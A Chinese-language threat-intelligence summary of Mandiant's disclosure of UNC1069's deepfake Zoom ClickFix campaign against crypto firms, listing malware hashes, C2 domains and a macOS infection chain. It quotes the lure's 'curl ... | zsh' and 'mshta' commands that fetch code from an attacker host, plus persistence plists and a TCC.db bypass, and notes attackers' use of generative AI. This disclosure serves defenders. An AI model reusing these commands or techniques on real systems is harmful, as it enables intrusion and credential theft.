# [事件] Google Mandiant披露UNC1069深度伪造Zoom会议ClickFix链（2026-02）：劫持高管Telegram诱入假视频会以音频故障诱导macOS终端执行

* **攻击类型**：高级威胁组织（朝鲜关联 `UNC1069`）AI 深度伪造社工钓鱼 / Telegram 高管账号劫持 / ClickFix 假视频会议音频排障终端命令诱导 / macOS 多阶段窃密与 TCC 绕过收割
* **活跃时间与地区**：`UNC1069` 自 2018 年起持续活跃，2023 年起重心转向 Web3/加密行业，2025 年持续针对支付、经纪、质押与钱包基础设施；Mandiant 于 2026 年 2 月 10 日发布调查披露 · 全球金融服务、科技制造、交通与加密货币/DeFi 行业（涵盖 Web3 初创企业、中心化交易所 CEX、软件开发商与风投机构 VC；本起应急响应单台主机共植入 7 个独立恶意软件家族）
* **涉事软件与样本**：
  * **伪装载体与诱饵域名**：被盗加密企业高管 Telegram 账号、Calendly 30 分钟会议预约链接、高仿 Zoom 站点 `zoom[.]uswe05[.]us`、疑似 AI Deepfake 生成的另一加密企业 CEO 视频、伪造“Google Docs 离线编辑”浏览器扩展（Chrome/Brave）
  * **7 大恶意家族与哈希 / 路径 / C2**：
    1. `WAVESHAPER`（C++ 加壳后门，路径 `/Library/Caches/com.apple.mond`，SHA-256：`b525837273dde06b86b5f93f9aeC2C29665324105b0b66f6df81884754f8080d`，YARA 关联 MD5：`c91725905b273e81e9cc6983a11c8d60`、`eb7635f4836c9e0aa4c315b18b051cb5`）
    2. `HYPERCALL`（Go 下载器，路径 `/Library/SystemSettings/com.apple.system.settings`，SHA-256：`c8f7608d4e19f6cb03680941bbd09fe969668bcb09c7ca985048a22e014dffcd`；配置文件 `/Library/SystemSettings/.CacheLogs.db`，SHA-256：`03f00a143b8929585c122d490b6a3895d639c17d92C2223917e3a9ca1b8d30f9`；C2：`wss://supportzm[.]com`、`wss://zmsupport[.]com`）
    3. `HIDDENCALL`（Go 后门，由 `HYPERCALL` 反射加载至内存执行）
    4. `SILENCELIFT`（C/C++ 驻留信标后门，路径 `/Library/Fonts/com.apple.logd`，SHA-256：`c3e5d878a30a6c46e22d1dd2089b32086c91f13f8b9c413aa84e1dbaa03b9375`，MD5：`4e4f2dfe143ba261fd8a18d1c4b58f2e`；C2：`support-zoom[.]us`）
    5. `DEEPBREATH`（Swift 窃密器，路径 `/Library/Caches/System Settings`，SHA-256：`b452C2da7c012eda25a1403b3313444b5eb7C2c3e25eee489f1bd256f8434735`）
    6. `SUGARLOADER`（C++ 下载器，路径 `/Library/OSRecovery/SystemUpdater`，SHA-256：`1a30d6cdb0b98feed62563be8050db55ae0156ed437701d36a7b46aabf086ede`，MD5：`3712793d3847dd0962361aa528fa124c`；配置 `/Library/OSRecovery/com.apple.os.config`；C2：`breakdream[.]com:443`、`dreamdie[.]com:443`）
    7. `CHROMEPUSH`（C++ 浏览器扩展与 Native Messaging 窃密器，路径 `/Users/<user>/Library/Application Support/Google/Chrome/NativeMessagingHosts/Brave Browser Docs`、`Google Chrome Docs` 及 `/Library/Caches/chromeext`，SHA-256：`603848f37ab932dccef98ee27e3c5af9221d3b6ccfe457ccf93cb572495ac325`；上传 C2：`hxxp://cmailer[.]pro:80/upload`）
  * **初始载荷投递域**：`mylingocoin[.]com`
  * **高危权限与绕过机制**：macOS 终端管道 `curl | zsh` 执行、AppleScript 后台自启（`-autodata`）、利用具备完全磁盘访问权限（FDA）的 `Finder` 篡改用户 `TCC.db`、LaunchDaemon 开机自启、Chrome/Brave Native Messaging Host 持久化、Telegram 进程中断（`pkill -STOP` / `CONT`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：劫持高管 Telegram 账号建立信任并发送 Calendly 预约

* **行为序列与强迫交互**：
  1. `UNC1069` 针对金融科技及加密货币/DeFi 行业目标展开定向社工：攻击者首先接管了某加密货币企业高管的真实 Telegram 账号（该高管事后曾在另一社交平台发帖向联系人发出账号被盗警告）。
  2. 攻击者以该高管身份在 Telegram 上主动联系受害者并寒暄建立融洽信任关系，随后发送一条 Calendly 日程链接，邀请对方预约一场 30 分钟的视频会议。
  3. Calendly 会议实际跳转链接指向攻击者自建的高仿 Zoom 钓鱼基础设施域名 `zoom[.]uswe05[.]us`。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 攻击者操控被盗的加密货币公司高管 Telegram 账号与受害者建立融洽沟通，随后发出一条 Calendly 会议预约链接邀请参加一场 30 分钟的视频会议，会议地址实为高仿 Zoom 域名 `zoom[.]uswe05[.]us`。

![阶段 1 实景（报告原图）：UNC1069 全球受害行业与地域分布图（覆盖金融服务、高科技制造与交通领域）](../../assets/report_screenshots/p1_perm/cloud-google-com-c087fb5ad9_d5ebcfde.png)

#### 阶段 2：假 Zoom 会议播放疑似 Deepfake 高管视频与音频故障制造

* **行为序列与强迫交互**：
  1. 受害者点击预约链接进入 `zoom[.]uswe05[.]us` 假冒 Zoom 会议页面后，画面中出现另一家加密货币公司 CEO 的视频画面；据受害者反馈，该视频画面高度疑似 AI 深度伪造（Deepfake）生成（Mandiant 指出该手法与公开报道的同类 Deepfake 视频会议案件一致，且已知 `UNC1069` 及与其重叠的 `Bluenoroff` 在社工与侦察阶段使用 Gemini、GPT-4o 等生成式 AI 编辑图像/视频）。
  2. 在“视频通话”进行期间，假会议网页故意制造出用户无法听到声音、音频故障的假象，以此触发 ClickFix 社工诱导。
* **真实诱骗原话 / 界面文案**：

> **【ClickFix 伪装界面提示】**
> * 原文引号词：`"meeting"`（假会议室）、`"troubleshooting"`（故障排查命令面板）
>
> **【原文转述话术】**
> * 假 Zoom 会议页面播放疑似另一家加密企业 CEO 的 Deepfake 视频，并向终端用户营造出现音频问题的假象，随后页面针对 macOS 与 Windows 双平台分别展示一套“故障排查（troubleshooting）”命令序列，引导用户在本地终端执行以“修复音频故障”。

#### 阶段 3：诱骗 macOS 终端粘贴执行 ClickFix 混淆修复命令

* **行为序列与强迫交互**：
  1. 假 Zoom 页面将一条恶意 `curl | zsh` 远控下载指令夹杂在看似正常的苹果音频硬件诊断与系统更新命令之间（同时网页源码中还恢复出针对 Windows 的 `mshta` 变体命令），诱导受害者在终端中复制并执行整段“音频排查脚本”。
  2. 受害者粘贴执行后，命令首先调用 `system_profiler` 和 `softwareupdate` 伪装排查音频设备，中间的 `curl -A audio -s hxxp://mylingocoin[.]com/audio/fix/6454694440 | zsh` 立即触发初始感染链。
  3. 紧接着系统出现 AppleScript 执行记录，随后向主机释放首个恶意 Mach-O 可执行文件 `WAVESHAPER`，正式穿透浏览器隔离与 Gatekeeper 拦截。
* **真实诱骗原话 / 界面文案**：

> **【假 Zoom 页面提供的 macOS 端“音频排障”命令全文（Figure 1）】**
> ```bash
> system_profiler SPAudioData
> softwareupdate --evaluate-products --products audio --agree-to-license
> curl -A audio -s hxxp://mylingocoin[.]com/audio/fix/6454694440 | zsh
> system_profiler SPSoundCardData
> softwareupdate --evaluate-products --products soundcard
> system_profiler SPSpeechData
> softwareupdate --evaluate-products --products speech --agree-to-license
> ```
>
> **【同页面恢复的 Windows 端“音频排障”命令全文（Figure 2）】**
> ```bat
> setx audio_volume 100
> pnputil /enum-devices /connected /class "Audio"
> mshta hxxp://mylingocoin[.]com/audio/fix/6454694440
> wmic sounddev get Caption, ProductName, DeviceID, Status
> msdt -id AudioPlaybackDiagnostic
> exit
> ```

#### 阶段 4：七家族级联投递、内存反射加载与多通道持久化控制

* **行为序列与强迫交互**：
  1. `WAVESHAPER` 驻留后台进程采集主机指纹（UID、用户名、主机名、时区、开机时间、硬件型号、CPU、OS 版本、近期软件与进程列表）并释放 Go 下载器 `HYPERCALL`。
  2. `HYPERCALL` 读取 RC4 加密配置 `/Library/SystemSettings/.CacheLogs.db`，通过 TCP 443 端口连接 WebSocket C2（`wss://supportzm[.]com`、`wss://zmsupport[.]com`）执行三路并行扩展：
     * **路径 A（内存反射加载远控）**：下载并利用 `NSCreateObjectFileImageFromMemory` 在内存中反射加载 Go 后门 `HIDDENCALL`，向攻击者提供交互式键盘远控能力，进而投放 Swift 窃密器 `DEEPBREATH`。
     * **路径 B（持久化加载浏览器窃密器）**：释放 C++ 下载器 `SUGARLOADER`，并通过管理员/高权限创建系统级 LaunchDaemon（`/Library/LaunchDaemons/com.apple.system.updater.plist`）指向 `/Library/OSRecovery/SystemUpdater` 实现开机自启；`SUGARLOADER` 连接 `breakdream[.]com:443` 或 `dreamdie[.]com:443` 部署 C++ 数据窃取器 `CHROMEPUSH`。
     * **路径 C（轻量信标与 Telegram 干扰）**：执行极简后门 `SILENCELIFT`，从 `/Library/Caches/.Logs.db` 读取唯一 ID 并获取锁屏状态向 `support-zoom[.]us` 回传；若具备 root 权限，还可主动使用 `pkill -STOP -f` / `pkill -CONT -f` 干扰受害者 Telegram 通信。

![阶段 4 实景（报告原图）：UNC1069 完整攻击链拓扑（Telegram + Calendly + 假 Zoom 会议 → ZSH ClickFix → 7 个 macOS 恶意软件家族级联）](../../assets/report_screenshots/p1_perm/cloud-google-com-c087fb5ad9_191171c3.png)

#### 阶段 5：Finder 代理篡改 TCC 数据库与全量敏感资产/浏览器扩展收割

* **行为序列与强迫交互**：
  1. **绕过 macOS TCC 隐私保护（`DEEPBREATH`）**：不弹出任何系统敏感目录授权提示框，而是利用具备完全磁盘访问权限（FDA）的 `Finder` 应用重命名用户 `com.apple.TCC` 文件夹并将 `TCC.db` 复制到临时目录，随后向数据库注入自身对桌面（Desktop）、文稿（Documents）和下载（Downloads）目录的访问权限，再恢复原位；之后通过 AppleScript 带 `-autodata` 参数在后台静默重启自身。
  2. **系统级资产打包外传**：获得宽泛文件系统访问权后，`DEEPBREATH` 窃取用户登录钥匙串（`login.keychain-db`）、Chrome/Brave/Edge 全配置文件夹下的 Cookie/Login Data/Local Extension Settings、两个不同版本的 Telegram 用户数据以及 Apple Notes（`group.com.apple.notes`）数据库，压缩为 ZIP 后经 `curl` 外传。
  3. **浏览器原生消息持久化与持续监听（`CHROMEPUSH`）**：将自身注册为 Chromium 内核浏览器的 Native Messaging Host（复制至 `%HOME%/Library/Application Support/Google/Chrome/NativeMessagingHosts/Google Chrome Docs` 及 `Brave Browser Docs`，写入 `com.google.docs.offline.json`），伪装成“Google Docs 离线编辑扩展”（`chrome-extension://hennhnddfkgohngcngmflkmejacokfik/`），随浏览器启动而自动运行。依据 `%HOME%/Library/Application Support/com.apple.os.receipts/setting.db` 中的 JSON 配置（`cap_on`、`cap_time`、`coo_on`、`coo_time`、`key_on`），持续按浏览器分目录（`c`/`b`/`a`/`e`/`u`）记录屏幕截图（`CAYYMMDDhhmmss.dat`）、键盘击键与账密输入（`KLYYMMDDhhmmss.dat`）以及 Cookie（`CK_<browser_identifier><unknown_id>.dat`），并通过 HTTP POST 上传至 `hxxp://cmailer[.]pro:80/upload`。

---

### 真实样本静态逆向与代码对抗特征

* **XProtect 行为数据库（XPdb）取证溯源**：即便受害主机未部署 EDR 且部分恶意文件已被删除，macOS 内置 XProtect 行为服务（XBS）会在 `/var/protected/xprotect/XPdb`（SQLite 3）中记录违反行为规则的可执行文件路径、SHA-256 哈希与精确时间戳，从而完整复原 `WAVESHAPER` 至后续 6 个家族的执行时序。
* **`SUGARLOADER` 持久化 LaunchDaemon 配置（Figure 4）**：
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Label</key>
	<string>com.apple.system.updater</string>
	<key>ProgramArguments</key>
	<array>
	<string>/Library/OSRecovery/SystemUpdater</string>
	</array>
	<key>RunAtLoad</key>
 	<true/>
	<key>KeepAlive</key>
	<false/>
	<key>ExitTimeOut</key>
	<integer>10</integer>
</dict>
</plist>
```
* **`HYPERCALL` WebSocket C2 通信协议与 Rosetta AOT 反射加载特征（Figure 6–10 & 11–14）**：
  * 使用 16 字节硬编码 RC4 密钥解密配置后，通过 WebSocket 与 C2 依次交互 `{"type": "loader", "client_id": <client_id>}`、`{"type": "get_binary", "system": "darwin"}`、`{"type": "end_chunks"}` 与 `{"type": "down_ok"}`，等待 3 秒后调用 `NSCreateObjectFileImageFromMemory` 反射加载动态库（在 `/tmp/` 生成 `NSCreateObjectFileImageFromMemory-[A-Za-z0-9]{8}` 临时文件并触发 x86_64 Rosetta AOT 转译缓存）。
  * Rosetta AOT 符号表暴露其与 `HIDDENCALL` 共享同一 Golang 开发框架（`/Users/mac/Documents/go_t/t_loader/...` 与 `t_` 命名规范，含 `t_loader/inject_mac._Cfunc_InjectDylibFromMemory`、`_t/common.rc4_encode`、`_t/common.rsp_inject_explorer`、`_t/common.rsp_new_shell` 等）。
* **`CHROMEPUSH` 伪造 Google Docs 离线扩展 Native Messaging 清单（Figure 15）**：
```json
{
  "name": "com.google.docs.offline",
  "description": "Native messaging for Google Docs Offline extension",
  "path": "%HOME%/Library/Application Support/Google/Chrome/NativeMessagingHosts/Google Chrome Docs",
  "type": "stdio",
  "allowed_origins": [ "chrome-extension://hennhnddfkgohngcngmflkmejacokfik/" ]
}
```
* **`DEEPBREATH` TCC 劫持与窃密关键 YARA 特征（`G_Datamine_DEEPBREATH_1`）**：
  * 包含参数 `-fakedel`、`-autodat`、`-datadel`、`-extdata` 及标识字符串 `TccClickJack`；通过 AppleScript 操作 `com.apple.TCC` 与 `/TCC.db` 目录，并定位 `/group.com.apple.notes`、`.keepcoder.Telegram` 及 Chrome/Brave/Edge 的 `/Local Extension Settings`、`/Cookies`、`/Login Data`，经 `"cp -rf "` 打包后外传。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [UNC1069 Targets Cryptocurrency Sector with New Tooling and AI-Enabled Social Engineering - Google Cloud Blog (Mandiant)](https://cloud.google.com/blog/topics/threat-intelligence/unc1069-targets-cryptocurrency-ai-social-engineering)
